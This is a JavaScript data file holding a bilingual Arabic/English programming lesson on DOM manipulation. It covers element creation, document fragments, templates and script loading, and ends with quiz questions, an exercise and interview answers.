      sec('creating', t('إنشاء وإضافة وحذف العناصر', 'Creating, inserting and removing elements'), [
        code('javascript', `
          const ul = document.querySelector('.menu');

          const li = document.createElement('li');
          li.textContent = 'Taameya';
          li.dataset.price = '10';
          ul.append(li);

          ul.prepend(Object.assign(document.createElement('li'), { textContent: 'Specials' }));
          ul.firstElementChild.after('Plain text node');
          ul.lastElementChild.remove();

          ul.insertAdjacentHTML('beforeend', '<li data-price="20">Fries</li>');
          ul.replaceChildren();
        `, {
          notes: [
            [3, '`createElement` بيعمل element في الذاكرة. مش هيظهر لحد ما تضيفه للـ document.', '`createElement` builds an element in memory. It is not visible until inserted into the document.'],
            [6, '`append` بيضيف في الآخر وبيقبل أكتر من node أو strings (بتتحول text nodes آمنة).', '`append` inserts at the end and accepts several nodes or strings (converted to safe text nodes).'],
            [9, '`before` و `after` و `replaceWith` و `remove` بيشتغلوا على العنصر نفسه من غير ما تحتاج الـ parent.', '`before`, `after`, `replaceWith` and `remove` act on the element itself without needing the parent.'],
            [12, '`insertAdjacentHTML` أسرع من `innerHTML +=` لأنه مش بيعيد بناء العناصر الموجودة، بس عنده نفس خطر الـ XSS.', '`insertAdjacentHTML` is faster than `innerHTML +=` because it does not rebuild existing children, but it carries the same XSS risk.'],
            [13, '`replaceChildren()` من غير arguments بيفضي العنصر. أنضف من `innerHTML = \'\'`.', '`replaceChildren()` with no arguments empties the element, cleaner than `innerHTML = \'\'`.'],
          ],
        }),
        mistake(
          "إنك تعمل `list.innerHTML += '<li>…</li>'` جوه loop. كل مرة الـ browser بيحول المحتوى كله لـ string، يعمله parse من الأول، ويرمي العناصر القديمة بالـ event listeners بتاعتها. بطيء جدًا وبيكسر الـ listeners.",
          "Doing `list.innerHTML += '<li>…</li>'` in a loop. Each time the browser serializes all content, re-parses it and discards the old elements along with their listeners. Very slow, and it breaks listeners.",
        ),
        h('إضافة عناصر كتير بكفاءة', 'Inserting many elements efficiently'),
        code('javascript', `
          const products = await (await fetch('/api/products')).json();

          const fragment = document.createDocumentFragment();
          for (const p of products) {
            const li = document.createElement('li');
            li.textContent = \`\${p.name} — \${p.price} EGP\`;
            fragment.append(li);
          }
          document.querySelector('#list').append(fragment);
        `, {
          notes: [
            [3, 'الـ `DocumentFragment` container خفيف مش جزء من الصفحة. التعديل عليه مش بيعمل layout.', 'A `DocumentFragment` is a lightweight container outside the page. Changes to it trigger no layout.'],
            [9, 'insert واحد للـ document = invalidation واحدة بدل 1000. الـ fragment بيتفضى وولاده بيتنقلوا.', 'One insertion into the document means one invalidation instead of 1000. The fragment empties as its children move.'],
          ],
        }),
        code('html', `
          <template id="product-card">
            <article class="card">
              <h3 class="name"></h3>
              <p class="price"></p>
              <button class="add">Add to cart</button>
            </article>
          </template>

          <script>
            const tpl = document.getElementById('product-card');
            function renderCard(product) {
              const card = tpl.content.cloneNode(true);
              card.querySelector('.name').textContent = product.name;
              card.querySelector('.price').textContent = product.price + ' EGP';
              card.querySelector('.add').dataset.id = product.id;
              return card;
            }
            document.querySelector('#grid').append(renderCard({ id: 7, name: 'Koshari', price: 45 }));
          </script>
        `, {
          title: t('الـ `<template>` لـ markup متكرر', '`<template>` for repeated markup'),
          notes: [
            [1, 'محتوى `<template>` مش بيترسم ولا بيتنفذ؛ هو قالب جاهز.', '`<template>` content is neither rendered nor executed; it is an inert blueprint.'],
            [12, '`cloneNode(true)` بيعمل نسخة عميقة. بنملاها بـ `textContent` فالـ markup ثابت والـ data آمنة.', '`cloneNode(true)` makes a deep copy, filled with `textContent`, so the markup is fixed and the data is safe.'],
          ],
        }),
        playground({
          title: t('جرب: قايمة مشتريات', 'Try it: a shopping list'),
          html: `
            <form id="f"><input id="item" placeholder="Item" required> <button>Add</button></form>
            <ul id="list"></ul>
            <p>Total items: <span id="count">0</span></p>
          `,
          css: `
            li.done { text-decoration: line-through; opacity: .6; }
            li { cursor: pointer; padding: 2px 0; }
          `,
          js: `
            const list = document.getElementById('list');
            const count = document.getElementById('count');
            document.getElementById('f').addEventListener('submit', (e) => {
              e.preventDefault();
              const input = document.getElementById('item');
              const li = document.createElement('li');
              li.textContent = input.value;
              li.addEventListener('click', () => li.classList.toggle('done'));
              list.append(li);
              count.textContent = list.children.length;
              input.value = '';
              console.log('added', li.textContent);
            });
          `,
        }),
      ]),

      sec('loading', t('امتى الـ DOM يبقى جاهز؟', 'When is the DOM ready?'), [
        p(
          "لو السكريبت في الـ `<head>` من غير attributes، بيتنفذ قبل ما الـ body يتعمله parse، فـ `querySelector` هيرجع `null`. الحلول الحديثة:",
          "A plain script in `<head>` runs before the body is parsed, so `querySelector` returns `null`. Modern solutions:",
        ),
        table(
          [t('الطريقة', 'Approach'), t('بيتنفذ امتى', 'Runs when'), t('ملاحظة', 'Note')],
          ['`<script defer>`', t('بعد الـ parsing، قبل `DOMContentLoaded`، بالترتيب', 'After parsing, before `DOMContentLoaded`, in order'), t('الاختيار الافتراضي', 'The default choice')],
          ['`<script type="module">`', t('زي defer تلقائيًا', 'Deferred automatically'), t('مع `import`/`export`', 'With `import`/`export`')],
          ['`<script async>`', t('أول ما يتحمل، من غير ترتيب', 'As soon as downloaded, unordered'), t('analytics وحاجات مستقلة', 'Analytics and independent scripts')],
          ['`DOMContentLoaded`', t('الـ HTML اتعمله parse (من غير ما يستنى الصور)', 'HTML parsed (without waiting for images)'), t('لما مش متحكم في مكان السكريبت', 'When you do not control script placement')],
          ['`load`', t('كل حاجة اتحملت (صور، fonts)', 'Everything loaded (images, fonts)'), t('نادرًا', 'Rarely needed')],
        ),
        info(
          "تفاصيل `defer` و `async` موجودة في [[html]]. الفكرة هنا إن كود الـ DOM لازم يشتغل بعد ما العناصر تبقى موجودة.",
          "`defer` and `async` are detailed in [[html]]. The point here is that DOM code must run after the elements exist.",
        ),
      ]),
    ],
    quiz: [
      {
        q: t('`document.querySelector(\'.x\')` بيرجع إيه لو مفيش match؟', 'What does `document.querySelector(\'.x\')` return when nothing matches?'),
        options: ['`undefined`', '`null`', t('NodeList فاضية', 'An empty NodeList'), t('بيرمي error', 'It throws')],
        answer: 1,
        explanation: t('`querySelector` بيرجع `null`، و `querySelectorAll` بيرجع NodeList فاضية.', '`querySelector` returns `null`; `querySelectorAll` returns an empty NodeList.'),
        difficulty: 'beginner',
      },
      {
        q: t('أنهي واحدة آمنة لعرض تعليق كتبه مستخدم؟', 'Which is safe for rendering a user-written comment?'),
        options: ['`el.innerHTML = comment`', '`el.textContent = comment`', "`el.insertAdjacentHTML('beforeend', comment)`", '`document.write(comment)`'],
        answer: 1,
        explanation: t('الـ textContent بيعامل الـ input كنص، فمفيش HTML بيتعمله parse ولا scripts بتتنفذ.', 'textContent treats input as text, so no HTML is parsed and no script runs.'),
        difficulty: 'beginner',
      },
      {
        q: t('المستخدم كتب "Ali" في input الـ HTML بتاعه `value="Mona"`. `input.getAttribute(\'value\')` بيرجع إيه؟', 'A user types "Ali" into an input written as `value="Mona"`. What does `input.getAttribute(\'value\')` return?'),
        options: ['"Ali"', '"Mona"', '""', 'null'],
        answer: 1,
        explanation: t('الـ attribute بيمثل القيمة الابتدائية. القيمة الحالية في `input.value`.', 'The attribute holds the initial value; the current one is in `input.value`.'),
        difficulty: 'intermediate',
      },
      {
        q: t('ليه `DocumentFragment` بيحسن الأداء؟', 'Why does a `DocumentFragment` improve performance?'),
        options: [t('عشان بيستخدم GPU', 'It uses the GPU'), t('عشان بيجمع العناصر برّه الصفحة ويضيفهم في عملية واحدة', 'It collects nodes off-page and inserts them in one operation'), t('عشان بيعمل cache للـ HTML', 'It caches HTML'), t('عشان بيمنع XSS', 'It prevents XSS')],
        answer: 1,
        explanation: t('تعديل واحد على الـ document الحقيقي بدل كتير.', 'One mutation of the live document instead of many.'),
        difficulty: 'intermediate',
      },
    ],
    exercises: [
      {
        title: t('اعرض منيو من JSON', 'Render a menu from JSON'),
        difficulty: 'beginner',
        requirements: [
          t('عندك array من `{ id, name, price, spicy }`. اعرضها كـ cards جوه `#menu` باستخدام `<template>`.', 'Given an array of `{ id, name, price, spicy }`, render cards inside `#menu` using a `<template>`.'),
          t('ضيف class اسمها `spicy` للأصناف الحراقة.', 'Add a `spicy` class to spicy dishes.'),
          t('حط الـ `id` في `data-id` على الـ card.', 'Put `id` in `data-id` on the card.'),
          t('إضافة واحدة للـ DOM بس، ومن غير `innerHTML` للـ data.', 'Only one insertion into the DOM, and no `innerHTML` for data.'),
        ],
        solution: {
          lang: 'html',
          code: `
<template id="dish">
  <article class="dish"><h3></h3><span class="price"></span></article>
</template>
<section id="menu"></section>

<script>
  const dishes = [
    { id: 1, name: 'Koshari', price: 45, spicy: true },
    { id: 2, name: 'Ful', price: 20, spicy: false },
    { id: 3, name: 'Hawawshi', price: 70, spicy: true },
  ];

  const tpl = document.getElementById('dish');
  const frag = document.createDocumentFragment();

  for (const d of dishes) {
    const node = tpl.content.cloneNode(true);
    const card = node.querySelector('.dish');
    card.dataset.id = d.id;
    card.classList.toggle('spicy', d.spicy);
    card.querySelector('h3').textContent = d.name;
    card.querySelector('.price').textContent = d.price + ' EGP';
    frag.append(node);
  }
  document.getElementById('menu').append(frag);
</script>
`,
        },
        explanation: t(
          'الـ template بيفصل الـ markup عن الـ data، والـ fragment بيخلي الإضافة للصفحة مرة واحدة، والـ textContent بيمنع أي HTML جاي من الـ data.',
          'The template separates markup from data, the fragment makes a single page insertion, and textContent neutralizes any HTML in the data.',
        ),
      },
    ],
    interview: [
      {
        q: t('إيه الفرق بين `textContent` و `innerText` و `innerHTML`؟', 'What is the difference between `textContent`, `innerText` and `innerHTML`?'),
        a: t(
          '`textContent` بيتعامل مع النص الخام لكل الـ nodes حتى المخفية، وسريع وآمن. `innerText` بيرجع النص زي ما هو ظاهر (بيراعي CSS)، فبيحتاج layout وأبطأ. `innerHTML` بيعمل parse لـ HTML، فلو الـ string جاي من مستخدم ممكن يعمل XSS.',
          '`textContent` works with raw text of all nodes, including hidden ones, and is fast and safe. `innerText` returns text as rendered (CSS-aware), so it forces layout and is slower. `innerHTML` parses HTML, so a user-supplied string can cause XSS.',
        ),
        level: 'junior',
        kind: 'concept',
      },
      {
        q: t('إيه الفرق بين HTMLCollection و NodeList؟', 'What is the difference between an HTMLCollection and a NodeList?'),
        a: t(
          'الـ HTMLCollection (من `getElementsBy*` و `children`) فيها elements بس ودايمًا **live**. الـ NodeList ممكن تبقى live (`childNodes`) أو static (`querySelectorAll`) وممكن تحتوي text nodes. الـ NodeList عندها `forEach`، والاتنين مش arrays فاستخدم `Array.from` لو محتاج `map`/`filter`.',
          'An HTMLCollection (from `getElementsBy*` and `children`) contains only elements and is always **live**. A NodeList can be live (`childNodes`) or static (`querySelectorAll`) and may contain text nodes. NodeList has `forEach`; neither is an array, so use `Array.from` for `map`/`filter`.',
        ),
        level: 'mid',
        kind: 'concept',
      },
      {
        q: t('عندك قايمة فيها 5000 صف بتتعمل بـ `innerHTML +=` والصفحة بطيئة. هتصلحها إزاي؟', 'A 5000-row list is built with `innerHTML +=` and the page is slow. How do you fix it?'),
        a: t(
          'كل `+=` بيعمل serialize و parse للمحتوى كله، فده O(n²). هبني العناصر في `DocumentFragment` (أو string واحدة لو الـ data trusted) وأضيف مرة واحدة. ولو 5000 صف كتير على الشاشة أصلًا، هستخدم **virtualization** (أرسم الصفوف الظاهرة بس) أو pagination.',
          'Each `+=` serializes and re-parses everything, which is O(n²). Build the nodes in a `DocumentFragment` (or one string if the data is trusted) and insert once. If 5000 rows are too many to show anyway, use **virtualization** (render only visible rows) or pagination.',
        ),
        level: 'mid',
        kind: 'scenario',
      },
    ],
    related: ['browser-events', 'browser-rendering', 'html', 'security', 'react', 'angular'],
    realWorld: [
      t('أي widget من غير framework: modals، tabs، carousels.', 'Any framework-free widget: modals, tabs, carousels.'),
      t('الـ frameworks نفسها بتنادي الـ APIs دي تحت (React DOM، Angular renderer).', 'Frameworks call these same APIs under the hood (React DOM, Angular renderer).'),
      t('Browser extensions و scripts بتعدل صفحات موجودة.', 'Browser extensions and userscripts that modify existing pages.'),
    ],
  },
];

export default lessons;
